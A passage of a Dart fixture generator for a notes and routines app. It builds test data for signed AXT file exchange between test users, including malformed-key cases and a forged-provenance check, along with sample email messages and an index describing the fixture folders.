/// off the first Pills, reads the desktop core's file again and the later
/// files of Ada and of the catalog, takes every record of them an hour
/// later, and reads Ada's later file again. The later files are written
/// when they are missing or with `UPDATE_AXT=1`.
Future<Map<String, Object?>> _axtLater(
  Directory dir,
  Directory out,
  Store ada,
  Store ben,
  List<String> ids, {
  required List<String> takenCatalog,
  required List<String> takenRust,
}) async {
  final update = Platform.environment['UPDATE_AXT'] == '1';
  final laterFile = File('${dir.path}/later.axt');
  if (update || !laterFile.existsSync()) {
    // Signed with her AXT key, as her other files (ADR 0084).
    final seed = ada.axtKey ?? (throw StateError('Ada has no AXT key'));
    _writeBytes(laterFile, await _adaLaterAxt(seed, ids));
  }
  final catalogLaterFile = File('${dir.path}/catalog-later.axt');
  if (update || !catalogLaterFile.existsSync()) {
    _writeBytes(catalogLaterFile, await _catalogLaterAxt(ids.first));
  }
  Future<AxtFile> read(File file) =>
      AxtFiles(ben).read(file.readAsBytesSync(), wallClock: (utc) => utc);
  _held = DateTime.utc(2026, 11, 25, 14);
  final mark = ben.currentSeq();
  final [_, garden, _, pills, ...] = takenRust;
  Notes(ben).edit(garden, '# Garden\nWater the roses today');
  final pillsRoutine = Routines(ben).ofNote(pills).single;
  Routines(ben)
      .markDone(pillsRoutine.id, Occurrence(Day(2026, 11, 1), ClockTime(8, 0)));
  final again = await read(File('${dir.path}/from-rust.axt'));
  final later = await read(laterFile);
  final catalogLater = await read(catalogLaterFile);
  _held = DateTime.utc(2026, 11, 25, 15);
  final takenLater = AxtFiles(ben)
      .take(later, [for (final r in later.records) r.id]);
  final takenCatalogLater = AxtFiles(ben)
      .take(catalogLater, [for (final r in catalogLater.records) r.id]);
  _writeAfter(ben, mark, File('${out.path}/later.jsonl'));
  final laterAgain = await read(laterFile);
  return {
    'changed': {
      'garden': garden,
      'pills': pillsRoutine.id,
      'at': '2026-11-25T14:00:00.000Z',
    },
    'again': _axtFileJson(again),
    'later': {
      'later': _axtFileJson(later),
      'catalog-later': _axtFileJson(catalogLater),
    },
    'laterAt': '2026-11-25T15:00:00.000Z',
    'takenLater': takenLater,
    'takenCatalogLater': takenCatalogLater,
    'laterAgain': _axtFileJson(laterAgain),
    'fromAfterLater': {
      for (final id in [...takenCatalog, ...takenRust, ...takenLater])
        id: AxtFiles(ben).from(id)?.encode(),
    },
  };
}

/// AXT files (obf-1144, ADR 0056): Ada's Notes as records, the files of
/// both cores and of another app read by Ben, and what Ben takes of them.
Future<void> _axtFixture(Directory root) async {
  final out = Directory('${root.path}/axt')..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  final cy = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(Uint8List.fromList(List.filled(32, 99))),
  )..setLocalSetting('author', 'Cy');
  try {
    final notes = Notes(ada);
    final routines = Routines(ada);
    Schedule daily(int y, int m, int d, List<ClockTime> times, String rule) =>
        Schedule(
          start: Day(y, m, d),
          times: times,
          rule: Recurrence.parse(rule),
        );
    final shopping = notes.capture('Shopping\nMilk and #Eggs ☐ #eggs').id;
    final garden = notes
        .capture(
          '# Garden\nWater the **roses** #garden/roses',
          format: TextFormats.markdown,
        )
        .id;
    final dentist = notes.capture('Dentist\nAt the new place').id;
    final at10 = Occurrence(Day(2026, 12, 3), ClockTime(10, 0));
    final reminder = routines.spawn(
      dentist,
      Schedule(start: at10.day, times: [ClockTime(10, 0)]),
    );
    routines.markDone(reminder.id, at10);
    final pills = notes.capture('Pills\nWith water').id;
    routines.spawn(
      pills,
      daily(2026, 11, 1, [
        ClockTime(8, 0),
        ClockTime(20, 0),
      ], 'FREQ=DAILY;COUNT=10'),
    );
    final walk = notes.capture('Walk').id;
    routines.spawn(
      walk,
      daily(2026, 11, 1, [
        ClockTime(7, 15),
        ClockTime(19, 40),
      ], 'FREQ=DAILY;COUNT=4'),
    );
    final bins = notes.capture('Bins out').id;
    routines.spawn(
      bins,
      daily(2026, 11, 2, [], 'FREQ=WEEKLY;BYDAY=MO;UNTIL=20261228'),
    );
    final plants = notes.capture('Plants').id;
    routines.spawn(
      plants,
      Schedule(start: Day(2026, 12, 10), times: [ClockTime(9, 0)]),
    );
    routines.spawn(
      plants,
      daily(2026, 11, 5, [ClockTime(18, 0)], 'FREQ=WEEKLY'),
    );
    final old = notes.capture('Old').id;
    notes.trash(old);
    final ids = [shopping, garden, dentist, pills, walk, bins, plants, old];
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    // Her Profile, made after her Notes so their ids stay, and its AXT key
    // (ADR 0084) of counted bytes, which signs every file of hers.
    var profileIds = 0x1f00;
    Store.idMaker = () => (++profileIds).toRadixString(16).padLeft(32, '0');
    ada.applyProfileDefaults(name: 'Ada');
    final keep = secretBytes;
    secretBytes = _counted(8100);
    try {
      ada.makeAxtKey();
    } finally {
      secretBytes = keep;
    }
    final axtKey = {
      'setting': ada.localSetting(AxtKey.setting),
      'toSend': ada.axtKeyToSend,
      'publicKey': switch (ada.axtPublicKey) {
        final key? => hex(key),
        null => null,
      },
    };
    // Another Device of hers takes AXT keys as they are sent.
    profileIds = 0x1f10;
    final twin = Store.inMemory(
      clock: _clock,
      newKey: () =>
          SigningKey.fromSeed(Uint8List.fromList(List.filled(32, 98))),
    );
    final takes = <Map<String, Object?>>[];
    try {
      twin.applyProfileDefaults(name: 'Ada');
      final id = twin.ownProfile?.id;
      Map<String, Object?> key(int from, String? profile) => {
        'key': base64.encode(List<int>.generate(32, (i) => (from + i) & 0xff)),
        'profile': profile,
      };
      final unpadded = (key(30, id)['key'] as String).replaceAll('=', '');
      for (final (name, sent, plant) in <(String, Object?, String?)>[
        ('none', null, null),
        ('no map', 'key', null),
        ('no base64', {'key': 'no base64!', 'profile': id}, null),
        ('short', {'key': 'AQID', 'profile': id}, null),
        ('unpadded', {'key': unpadded, 'profile': id}, null),
        ('key not text', {'key': 5, 'profile': id}, null),
        ('no key', {'profile': id}, null),
        ('another Profile', key(50, 'another'), null),
        ("Ada's", ada.axtKeyToSend, null),
        ('none held', key(50, id), null),
        ('the same', key(50, id), null),
        ('smaller', key(10, id), null),
        ('larger', key(80, id), null),
        (
          'held for a Profile given up',
          key(10, id),
          jsonEncode(key(90, 'gone')),
        ),
      ]) {
        if (plant != null) twin.setLocalSetting(AxtKey.setting, plant);
        takes.add({
          'case': name,
          'plant': plant,
          'sent': sent,
          'taken': twin.takeAxtKey(sent),
          'held': twin.localSetting(AxtKey.setting),
          'toSend': twin.axtKeyToSend,
        });
      }
    } finally {
      twin.close();
    }
    final files = AxtFiles(ada);
    final dir = Directory(_axtFiles);
    final update = Platform.environment['UPDATE_AXT'] == '1';
    if (update) {
      _writeBytes(File('${dir.path}/from-dart.axt'), await files.write(ids));
      _writeBytes(File('${dir.path}/catalog.axt'), await _catalogAxt());
    }
    _held = DateTime.utc(2026, 11, 25, 12);
    final read = <String, Object?>{};
    final opened = <String, AxtFile>{};
    for (final name in ['from-dart', 'from-rust', 'catalog']) {
      final file = File('${dir.path}/$name.axt');
      // The desktop core writes its own file from this one's log.
      if (!file.existsSync() && update) continue;
      final bytes = file.readAsBytesSync();
      final axt = await AxtFiles(ben).read(bytes, wallClock: (utc) => utc);
      opened[name] = axt;
      read[name] = _axtFileJson(axt);
    }
    // Both cores' files are Ada's own, by her AXT key.
    final own = <String, Object?>{
      for (final name in ['from-dart', 'from-rust'])
        if (File('${dir.path}/$name.axt') case final file
            when file.existsSync())
          name: (await AxtFiles(ada).read(
            file.readAsBytesSync(),
            wallClock: (utc) => utc,
          )).fromOwnDevice,
    };
    var counted = 0x2000;
    Store.idMaker = () => (++counted).toRadixString(16).padLeft(32, '0');
    final vet = Places(ben).addArea('Vet');
    final catalog = opened['catalog']!;
    final fromRust = opened['from-rust'];
    final mark = ben.currentSeq();
    final takenCatalog = AxtFiles(ben)
        .take(catalog, [for (final r in catalog.records) r.id], place: vet.id);
    final takenRust = fromRust == null
        ? <String>[]
        : AxtFiles(ben)
              .take(fromRust, [for (final r in fromRust.records) r.id]);
    _writeAfter(ben, mark, File('${out.path}/taken.jsonl'));
    Map<String, Object?> fromOf() => {
      for (final id in [...takenCatalog, ...takenRust])
        id: AxtFiles(ben).from(id)?.encode(),
    };
    final from = fromOf();
    // Another person's Device writes `axtFrom` on a taken Note and on one
    // without it, later: neither counts.
    _held = DateTime.utc(2026, 11, 25, 13);
    final plain = Notes(ben).capture('Milk').id;
    final forged = AxtFrom(
      sender: 'ab' * 32,
      id: '3e4f5a6b-7c8d-4e9f-a0b1-c2d3e4f5a6b7',
      type: AxtTypes.note,
      version: 1,
    ).encode();
    final foreign = StringBuffer();
    for (final id in [takenCatalog.first, plain]) {
      final entry = cy.append(id, AxtKeys.from, forged);
      ben.insert(entry);
      foreign.writeln(jsonEncode(entry.toJson()));
    }
    _write(File('${out.path}/foreign.jsonl'), foreign.toString());
    final fromAfterForeign = fromOf();
    // Later files of both senders (obf-1147), once Ben took the desktop
    // core's file.
    final later = fromRust == null
        ? const <String, Object?>{}
        : await _axtLater(
            dir,
            out,
            ada,
            ben,
            ids,
            takenCatalog: takenCatalog,
            takenRust: takenRust,
          );
    // The catalog's file of other types (obf-1033, ADR 0085), written
    // when it is missing or with `UPDATE_AXT=1`: Ben reads it and takes
    // every record into Vet, the Visits going into Unsorted.
    final typesFile = File('${dir.path}/types.axt');
    if (update || !typesFile.existsSync()) {
      _writeBytes(typesFile, await _typesAxt());
    }
    _held = DateTime.utc(2026, 11, 25, 16);
    final types = await AxtFiles(ben)
        .read(typesFile.readAsBytesSync(), wallClock: (utc) => utc);
    final typesMark = ben.currentSeq();
    final takenTypes = AxtFiles(ben)
        .take(types, [for (final r in types.records) r.id], place: vet.id);
    _writeAfter(ben, typesMark, File('${out.path}/types.jsonl'));
    // The catalog's file of a cat (obf-1289), written when it is missing
    // or with `UPDATE_AXT=1`: Ben reads it and takes every record into
    // Vet, each linked record a part of the Pet's Note.
    final petsFile = File('${dir.path}/pets.axt');
    if (update || !petsFile.existsSync()) {
      _writeBytes(petsFile, await _petsAxt());
    }
    _held = DateTime.utc(2026, 11, 25, 17);
    final pets = await AxtFiles(ben)
        .read(petsFile.readAsBytesSync(), wallClock: (utc) => utc);
    final petsMark = ben.currentSeq();
    final takenPets = AxtFiles(ben)
        .take(pets, [for (final r in pets.records) r.id], place: vet.id);
    _writeAfter(ben, petsMark, File('${out.path}/pets.jsonl'));
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'fingerprints': axtTypeFingerprints,
        'manifest': axtManifest,
        'axtKey': axtKey,
        'takes': takes,
        'own': own,
        'notes': ids,
        'ids': {
          for (final id in ids) id: {for (final type in AxtTypes.taken) type: axtRecordId(id, type)},
        },
        'records': {
          for (final id in ids)
            if (files.axtRecordOf(id) case (final type, final value)) id: {'type': type, 'value': value},
        },
        'read': read,
        'times': {'taken': '2026-11-25T12:00:00.000Z', 'foreign': '2026-11-25T13:00:00.000Z'},
        'vet': vet.id,
        'takenCatalog': takenCatalog,
        'takenRust': takenRust,
        'from': from,
        'plain': plain,
        'fromAfterForeign': fromAfterForeign,
        ...later,
        'types': {
          'at': '2026-11-25T16:00:00.000Z',
          'read': _axtFileJson(types),
          'taken': takenTypes,
          'relations': {
            for (final id in takenTypes) id: [
                for (final r in Relations(ben).heldBy(id)) [r.id, r.kind, r.target, r.note],
              ],
          },
        },
        'pets': {
          'at': '2026-11-25T17:00:00.000Z',
          'read': _axtFileJson(pets),
          'taken': takenPets,
          'relations': {
            for (final id in takenPets) id: [
                for (final r in Relations(ben).heldBy(id)) [r.id, r.kind, r.target, r.note],
              ],
          },
          'parts': {
            for (final id in takenPets) id: [for (final p in Relations(ben).partsOf(id)) p.other.id],
          },
        },
      })}\n',
    );
  } finally {
    ada.close();
    ben.close();
    cy.close();
    _held = null;
  }
}

/// The lines of the Mails of `mail/inputs` (obf-1323), each name with
/// whether its lines end in a line feed alone, as a Mail saved by some
/// programs does; the rest end CRLF, as on the wire.
const _mailInputs = <String, (bool, List<String>)>{
  'plain.eml': (
    false,
    [
      'Return-Path: <ben@example.org>',
      'From: Ben Example <ben@example.org>',
      'To: Ann <ann@example.org>',
      'Subject: Dinner on Friday',
      'Date: Tue, 15 Dec 2026 09:30:00 +0100',
      'Message-ID: <plain-1@example.org>',
      'MIME-Version: 1.0',
      'Content-Type: text/plain; charset=utf-8',
      'Content-Transfer-Encoding: 8bit',
      '',
      'Hello Ann,',
      '',
      'dinner at nine? Bring the salad bowl.',
      '',
      'Ben',
    ],
  ),
  'html-inline-image.eml': (
    false,
    [
      'From: "Shop" <orders@shop.example>',
      'To: ann@example.org',
      'Subject: Your order 1234',
      'Date: Mon, 14 Dec 2026 18:05:12 +0000',
      'Message-ID: <html-2@shop.example>',
      'MIME-Version: 1.0',
      'Content-Type: multipart/related; boundary="rel"',
      '',
      '--rel',
      'Content-Type: text/html; charset=utf-8',
      '',
      '<html><body><h1>Thank you</h1>',
      '<p>Your order <b>1234</b> ships <i>tomorrow</i>.</p>',
      '<ul><li>Tea</li><li>Cups</li></ul>',
      '<p><a href="https://shop.example/orders/1234">Track it</a></p>',
      '<img src="cid:logo@shop.example" alt="Logo">',
      '</body></html>',
      '--rel',
      'Content-Type: image/png',
      'Content-Transfer-Encoding: base64',
      'Content-ID: <logo@shop.example>',
      'Content-Disposition: inline',
      '',
      'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGA',
      'WjR9awAAAABJRU5ErkJggg==',
      '--rel--',
    ],
  ),
  'alternative.eml': (
    false,
    [
      'From: carla@example.net',
      'To: ann@example.org',
      'Subject: Re: Plans',
      'Date: Sun, 13 Dec 2026 07:00:00 -0500',
      'Message-ID: <alt-3@example.net>',
      'MIME-Version: 1.0',
      'Content-Type: multipart/alternative; boundary="alt"',
      '',
      '--alt',
      'Content-Type: text/plain; charset=utf-8',
      '',
      'Plain words that the HTML replaces.',
      '--alt',
      'Content-Type: text/html; charset=utf-8',
      '',
      '<p>First line</p><p>Second line with <code>code</code></p>',
      '--alt--',
    ],
  ),
  'quoted-printable.eml': (
    false,
    [
      'From: =?ISO-8859-1?Q?J=FCrgen_M=FCller?= <juergen@example.de>',
      'To: ann@example.org',
      'Subject: =?ISO-8859-1?Q?Gr=FC=DFe_aus_M=FCnchen?=',
      'Date: Sat, 12 Dec 2026 12:00:00 +0100',
      'Message-ID: <qp-4@example.de>',
      'MIME-Version: 1.0',
      'Content-Type: text/plain; charset=iso-8859-1',
      'Content-Transfer-Encoding: quoted-printable',
      '',
      'Liebe Ann,',
      '',
      'sch=F6ne Gr=FC=DFe aus M=FCnchen. Dieser Satz ist so lang, dass er =',
      'umbrochen wurde.',
      '',
      'J=FCrgen',
    ],
  ),
  'pdf-attachment.eml': (
    false,
    [
      'From: Office <office@example.com>',
      'To: ann@example.org',
      'Subject: Invoice December',
      'Date: Fri, 11 Dec 2026 08:15:00 +0000',
      'Message-ID: <pdf-5@example.com>',
      'MIME-Version: 1.0',
      'Content-Type: multipart/mixed; boundary="mix"',
      '',
      '--mix',
      'Content-Type: text/plain; charset=utf-8',
      '',
      'The invoice is attached.',
      '--mix',
      'Content-Type: application/pdf; name="Invoice 2026-12.pdf"',
      'Content-Disposition: attachment; filename="Invoice 2026-12.pdf"',
      'Content-Transfer-Encoding: base64',
      '',
      'JVBERi0xLjQKMSAwIG9iago8PCAvVHlwZSAvQ2F0YWxvZyA+PgplbmRvYmoKdHJhaWxlcgo8PCAv',
      'Um9vdCAxIDAgUiA+PgolJUVPRgo=',
      '--mix--',
    ],
  ),
  'no-message-id.eml': (
    true,
    [
      'From: dora@example.org',
      'To: ann@example.org',
      'Subject: A note without an id',
      'MIME-Version: 1.0',
      'Content-Type: text/plain; charset=us-ascii',
      '',
      'Saved with line feeds alone, sent without a date.',
    ],
  ),
};

/// The bytes of the Mail [name] of [_mailInputs].
Uint8List _mailInput(String name) {
  final (lf, lines) = _mailInputs[name]!;
  final end = lf ? '\n' : '\r\n';
  return Uint8List.fromList(latin1.encode('${lines.join(end)}$end'));
}

/// The Mails of `mail/inputs` as fetched, and what each reads into
/// (`mail.json`, obf-1323): the desktop core must read each the same.
void _mailFixture(Directory root) {
  final dir = Directory('${root.path}/mail');
  Map<String, Object?> blob(List<int> bytes) => {
    'sha256': sha256.convert(bytes).toString(),
    'size': bytes.length,
  };
  final read = <String, Object?>{};
  for (final name in _mailInputs.keys) {
    final raw = _mailInput(name);
    _writeBytes(File('${dir.path}/inputs/$name'), raw);
    final mail = MailNote.read(raw);
    read[name] = mail == null
        ? null
        : {
            'cut': mail.cut,
            'date': mail.date?.toIso8601String(),
            'files': [
              for (final f in mail.files)
                {'mediaType': f.mediaType, 'name': f.name, ...blob(f.bytes)},
            ],
            'format': mail.format,
            'from': mail.from,
            'key': mail.key,
            'photos': [for (final p in mail.photos) blob(p)],
            'subject': mail.subject,
            'text': mail.text,
          };
  }
  _write(File('${dir.path}/mail.json'), '${_json.convert(read)}\n');
}

Future<void> main(List<String> args) async {
  if (args.length != 1) {
    stderr.writeln('usage: dart run tool/gen_fixtures.dart <fixtures dir>');
    exit(2);
  }
  final root = Directory(args[0])..createSync(recursive: true);
  // The Area keys every LAN session hands over, counted too.
  secretBytes = _counted(0);
  // A scenario dropped from the list leaves no folder behind.
  for (final old in root.listSync().whereType<Directory>()) {
    old.deleteSync(recursive: true);
  }
  final index = StringBuffer(
    '# Fixture corpus\n\n'
    'Generated by `packages/oldbrainfix_core/tool/gen_fixtures.dart` from '
    'the Dart core; the desktop core loads every `log.jsonl` and must read '
    'the same `expected.json`, which holds what each Note hands to '
    'another app among it. Do not edit by hand.\n\n'
    '- `schema.sql`: the tables and indexes of the store, and its version.\n'
    '- `signing.json`: entries signed by the writer key, with the bytes '
    'the signatures cover.\n'
    '- `area_icons.json`: the icon keys an Area or a Topic can carry, in '
    'the groups the look page shows (obf-1156).\n'
    '- `question_marks.json`: the background\'s shapes and their scatter '
    'over a region.\n'
    '- `schedules.json`: RRULEs read, written back or refused, schedules '
    'with their Occurrences, days normalised, and the instants of '
    'wall-clock times around daylight-saving switches in Central Europe.\n'
    '- `vcards.json`: vCard files of 2.1, 3.0 and 4.0 read into the '
    'cards of People and written again as vCard 3.0 (obf-1242), and a '
    'file in Latin-1 and one with a byte order mark decoded.\n'
    '- `ics.json`: Routines and Reminders as calendar files at a held '
    'stamp, the export of all of them and each shared on its own, with '
    'ends by COUNT and UNTIL, timed and all-day events and titles that '
    'need escaping and folding; the list of all of them by name, and '
    'names as typed in that order.\n'
    '- `routines/alarms.json`: the Agenda, alarm plan, Heads-ups, Missed '
    'Summary and Nudge of the `routines` log at held moments with this '
    'Device\'s '
    'settings, and of each Note the Occurrence due or Missed of each of '
    'its Routines and what its card ticks today, on the same clock.\n'
    '- `not-today/not_today.json`: what the Routines of the `not-today` '
    'log come to (#269): each with what is skipped, by Tomorrow too, and '
    'the Occurrences Tomorrow added, and at held moments the Agenda, the '
    'alarm plan, the Missed Summary, what each Note asks to check off, '
    'what the notifications may close and each Routine\'s history, its '
    'Streaks and its Adherence with the skips beside it.\n'
    '- `rings/rings.json`: what the `rings` log comes to (obf-1256): the '
    'shipped sounds, each Routine\'s Ring read, what planned sounds name, '
    'and at a held moment with this Device\'s sound and Quiet Hours the '
    'sound each alarm of the plan names.\n'
    '- `quiet-day/quiet_day.json`: what the `quiet-day` log comes to '
    '(obf-1044): the quiet days read, and at held moments the quiet '
    'stretch now lies in, the Agenda, the alarm plan, the Heads-ups, the '
    'Nudge, the Missed Summary, what each Note asks to check off, what the '
    'notifications may close and each Routine\'s history, with what a '
    'quiet day left undone counted as skipped.\n'
    '- `routine-pauses/pauses.json`: what the `routine-pauses` log comes '
    'to (obf-1378): the pauses read, and at held moments the pause each '
    'Routine is in, the Agenda, the alarm plan, the Heads-ups, the Missed '
    'Summary, what each Note asks to check off, what the notifications '
    'may close, each Routine\'s history and what Ask\'s `list_routines` '
    'hands out, with what started in a pause left out.\n'
    '- `markers/markers.json`: what the values of a later version in the '
    '`markers` log come to (ADR 0034): the Routines read and those whose '
    'schedule needs a newer version, by Note too, the people of the '
    'shared Area with their roles, what each Device may do there and '
    'which Areas go to it, the Overrides, each Routine\'s Ring '
    '(obf-1256); grant values, Profile records and schedule fields read '
    'as known or as of a later version.\n'
    '- `frogs/frogs.json`: each Frog of the `frogs` log, the open ones, '
    'those Done, the rotation, the Frogs of each Note, and the "Eat a '
    'frog" section the day before, on and after the clock held, on the '
    'same clock.\n'
    '- `tallies/tallies.json`: each Tally of the `tallies` log with its '
    'fields and what each multiplies, its bar length, whether it counts '
    'in sets and its number of sets, the Tallies in the lists, the '
    'entries of each with what each counts for its fields in millionths, '
    'everyone\'s '
    'and the user\'s own, its removed entries, its charts by day, week, month and year on the '
    'same clock, for each Check field at each of a few moments on the same '
    'clock the day it was last ticked, how many days ago, and how often '
    'this calendar week, from Monday, Saturday and Sunday, month and year '
    '(obf-1203), and the known units and a typed one converted both ways, '
    'shown and read in both systems, numbers kept and read back, and the '
    'system of a few regions.\n'
    '- `checklists/checklists.json`: each Checklist of the `checklists` '
    'log with its Lines in the order they show, their parents, what shows '
    'checked and their keys, the one-pass read of them, which Notes may '
    'become one, the text each goes back to as a plain Note, lines of text '
    'read as Lines, a text split at its line breaks, and keys made after '
    'and between others and told valid or not.\n'
    '- `checklist-routines/checklists.json`: the same of the '
    '`checklist-routines` log, and each Checklist as checked for the '
    'Occurrences of its Routines and Reminders with what is Done, the '
    'Occurrence each is on and how it shows from the day before the clock held to three days '
    'after, on the same clock.\n'
    '- `checklist-agenda/checklists.json`: the same of the '
    '`checklist-agenda` log; every `checklists.json` also holds the '
    'Checklists on today\'s Agenda with their open and total Lines and '
    'how each shows there, how each Note shows there by the user\'s own '
    'choice (#219) and whether the choice applies to it.\n'
    '- `features/features.json`: whether the first entries of the '
    '`features` log, as many as each read gives, read as Advanced.\n'
    '- `added-grammars/added_grammars.json`: after the first entries of '
    'the `added-grammars` log, as many as each read gives, the scopes of '
    'the grammars in the order the language picker shows them, the names '
    'of the person\'s own ones by scope, and the scope each of the fences '
    '`cbl`, `rs`, `rust` and `zz` names (obf-1037).\n'
    '- `area-order/area_order.json`: the ids of the Areas in the person\'s '
    'own order after the first entries of the `area-order` log, as many as '
    'each read gives.\n'
    '- `area-order-shown/area_order.json`: the ids of the Areas in the '
    'person\'s own order after the first entries of the `area-order-shown` '
    'log, as many as each read gives, by stored name (`stored`) and by the '
    'name the app shows (`shown`).\n'
    '- `hidden-from-ai/hidden_from_ai.json`: after the first entries of the '
    '`hidden-from-ai` log, as many as each read gives, the Notes and Areas '
    'marked Hidden from AI, the marks hiding each entity and whether the '
    'mark may be set on each id; and each refusal, the action with its ids '
    'and the marks it named, at the length of the log it was tried on.\n'
    '- `help/help.json`: the ids of the help Notes each step of the `help` '
    'scenario made, in the order it made them.\n'
    '- `help-aliases/profile.json`: the phone\'s signed Profile the '
    '`help-aliases` scenario\'s computer takes over.\n'
    '- `list-switch/kinds.json`: the kind of each Note of the '
    '`list-switch` log, with the name and description its text shows as; '
    'its `checklists.json` and `shopping.json` as for the logs above.\n'
    '- `shopping-lists/shopping.json`: each Shopping List of the '
    '`shopping-lists` log with its Lines in the order they show, the '
    'struck ones by the day they come back (#328), their '
    'reappear times, which are struck, the day each comes back, how far '
    'off it is, and the day '
    'an open one came back, the text each goes back to as a plain Note, and '
    'the lists on the Agenda with how each shows there and its open Lines '
    'by each value of the Device setting before #186, read at moments '
    'around the '
    'starts of the days they come back on the same clock; which Notes are '
    'one and may become one, how each list shows on the Agenda by each '
    'value of that setting and whether the choice applies to each Note, '
    'the Routines with what is Done, reappear '
    'times read, names as an added one is compared, the voice captures '
    'that still owe a list the items said and Transcripts split into the '
    'items said (#311).\n'
    '- `sent-checklist/`: Ada sends a Checklist to Ben (ADR 0030): her log '
    '(`sender.jsonl`) and Profile settings (`settings.json`), what sending '
    'wrote (`sent.jsonl`, ids counted from 0xa01, at held clocks), the '
    'file in format 2 (`checklist.$sentItemExtension`), what Ben\'s '
    'accepting wrote (`accepted.jsonl`, from 0xb01); Ben checks a Line '
    'and adds one (`receiver.jsonl`, from 0xc01); Ada renames, deletes and '
    'adds Lines (`changed.jsonl`, from 0xd01) and sends the update '
    '(`update.jsonl`, `update.$sentItemExtension`), which Ben applies '
    '(`updated.jsonl`, from 0xe01); Ada turns it back into a plain Note '
    'and sends that (`plain.jsonl`, `plain.$sentItemExtension`), which Ben '
    'applies (`plained.jsonl`, from 0x1001); what he reads and the changes '
    'at each step (`expected.json`).\n'
    '- `sent-shopping/`: Ada sends a Shopping List to Ben (ADR 0030), as '
    'for `sent-checklist/`, the file `shopping.$sentItemExtension`: one '
    'Line struck and one checked Once at hers, which stays with her; the '
    'others arrive open with their reappear times. Ben checks a Line and '
    'adds one; Ada renames, deletes and adds Lines and sends the update; '
    'she turns it back into a plain Note and sends that. Read on a UTC '
    'wall clock.\n'
    '- `sent-ring/`: Rings in a Sent Item (obf-1259, ADR 0015): Ada\'s log '
    '(`sender.jsonl`) and Profile settings (`settings.json`) with her Note '
    'Pills: a Routine ringing the bell every 10 minutes and escalating '
    'after 3, one ringing her own sound (`_ownSound(\'pills\')`, put '
    'beside the log) and escalating after 2, and a Reminder without a '
    'Ring. Sending (`sent.jsonl`, ids from 0xa01, `ring.oldbrain`), Ben '
    'accepting (`accepted.jsonl`, from 0xb01) and his Rings; he makes the '
    'morning ring the marimba and the evening re-nag every 5 minutes '
    '(`receiver.jsonl`, from 0xc01); Ada makes the morning urgent every '
    '15 minutes, the evening a recording (`_ownSound(\'pills, louder\')`) '
    'without Escalation and the Reminder the chime (`changed.jsonl`, '
    'from 0xd01) and sends the update (`update.jsonl`, '
    '`update.oldbrain`); what it changes (`rerung`), only the parts Ben '
    'left as sent, and Ben applying it (`updated.jsonl`, from 0xe01), the '
    'old sound let go. Her update changed by hand and signed again as a '
    'new Sent Item: a Ring of a later version (`later.oldbrain`, taken '
    'without it, `later.jsonl` from 0xf01), a sound none of the shipped '
    '(`gong.oldbrain`), and no Sent Item: a sound of 30 seconds '
    '(`long.oldbrain`), a Re-nag of 0 (`zero.oldbrain`), bytes not of the '
    'hash named (`mismatch.oldbrain`).\n'
    '- `sessions/sessions.json`, `session-swap/sessions.json`, '
    '`session-legacy/sessions.json`: the kind of each Note, each Note '
    'that is a Session with its setup, the Routine an older version left '
    'it on, the Routines that run it and the Tallies it picks from; each '
    'Routine that runs a Session with '
    'its pool, counts and rule, the Tallies it picks from and may pick, '
    'its Routine with what is Done, from entries too, and today\'s '
    'Occurrences with their picks, their targets and the entries recorded '
    'for them, the day before, on and after the clock held, on the same '
    'clock.\n'
    '- `history/history.json`: the schedules each Routine of the `history` '
    'log had, each with what is Done, and at held moments with this '
    'Device\'s snoozes, Streaks setting and the day weeks start on, the '
    'history of each: every Occurrence asked for or Done with its status, '
    'start, when it counts as Missed, when it was Done, early, on time or '
    'late, and snoozed, the Streaks, the last seven days and the Adherence '
    'of this week, this month, the last 30 days and January, on the same '
    'clock.\n'
    '- `note_history.json` in every scenario with a Note: the History of '
    'each Note (#193), newest first, each change with its kind, the '
    'values before and after, the format of its text, the name of who '
    'made it and whether this Device may use its text again.\n'
    '- `import/import.json`: what each Import of the `import` log came to '
    '(ADR 0036): the Area made, the Notes made, the files skipped and '
    'those an earlier Import made already (obf-1078); `earlier.json` the '
    'earlier Import found for a folder picked and its paths, by its Area, '
    'date and the paths it holds, or none.\n'
    '- `import-formats/`: the documents the Import of its log took, as '
    'they lie in a folder (`inputs/`), and for each, in the order handed '
    'over, its name, when it was last changed and, for AsciiDoc, Org, '
    'reStructuredText and HTML, the title and the Markdown the core reads '
    'it as (`documents.json`, #348); `import-formats.json` what the Import '
    'came to.\n'
    '- `keep/keep.json`: the same of the import from Google Keep of the '
    '`keep` log: the Area made, the Notes, Checklists and photos made, '
    'and what was skipped, by reason.\n'
    '- `pair_codes.json`: pair codes for a QR and for typing, codes as '
    'typed, what is no code and codes of a later version (ADR 0034), and '
    'addresses typed by hand for a paired Device as read or refused '
    '(#267).\n'
    '- `ask-tools/`: the tools of Ask on each Device (obf-1192, ADR 0063): '
    'Ada\'s log (`notes.jsonl`) with Notes in Areas and Topics, an Amend, '
    'a merged Note, a photo, a recording and files with their texts, one '
    'over 4000 characters, a Checklist, a Shopping List with a Line '
    'checked Once, Tallies, a Session, a Frog, Routines with check-offs '
    'and Heads-ups, a Reminder in the trash, Notes an Import, an AXT file '
    'and a Pack brought, a Login with a password, a one-time code and a '
    'passkey no tool hands out (obf-1195), an Account with Transactions '
    '(obf-1245), one in a category of the starter set and one in a '
    'category renamed (obf-1246), its IBAN, BIC and holder and a bank '
    'account a Person holds (obf-1363), and a Note, a Tally, an Account and an '
    'Area Hidden from '
    'AI; '
    'at a held clock on the European wall clock each tool called with '
    'sample arguments, its output as text and whether it is an error, '
    'with the system prompt, the tools\' schemas, the words the model is '
    'told, the time as it is told it, answers\' links checked against the '
    'Notes read, addresses a provider may be asked at or not, and the '
    'listing of the provider\'s models (obf-1249): its requests to '
    'Anthropic and to OpenAI-compatible providers with and without a key, '
    'replies of both shapes with a model twice, without a name and in '
    'spaces read to the models or to a refused key, an error or an '
    'unreadable reply, and the models offered once some are removed '
    '(`ask_tools.json`).\n'
    '- `ask-changes/`: the change tools of the phone\'s Ask once the user '
    'allowed them (obf-1288), every change tool of the desktop since '
    'obf-1355: Ada\'s log (`notes.jsonl`) with Areas and a '
    'Topic, two Areas of one name, Notes, an Amend, a Note with its place '
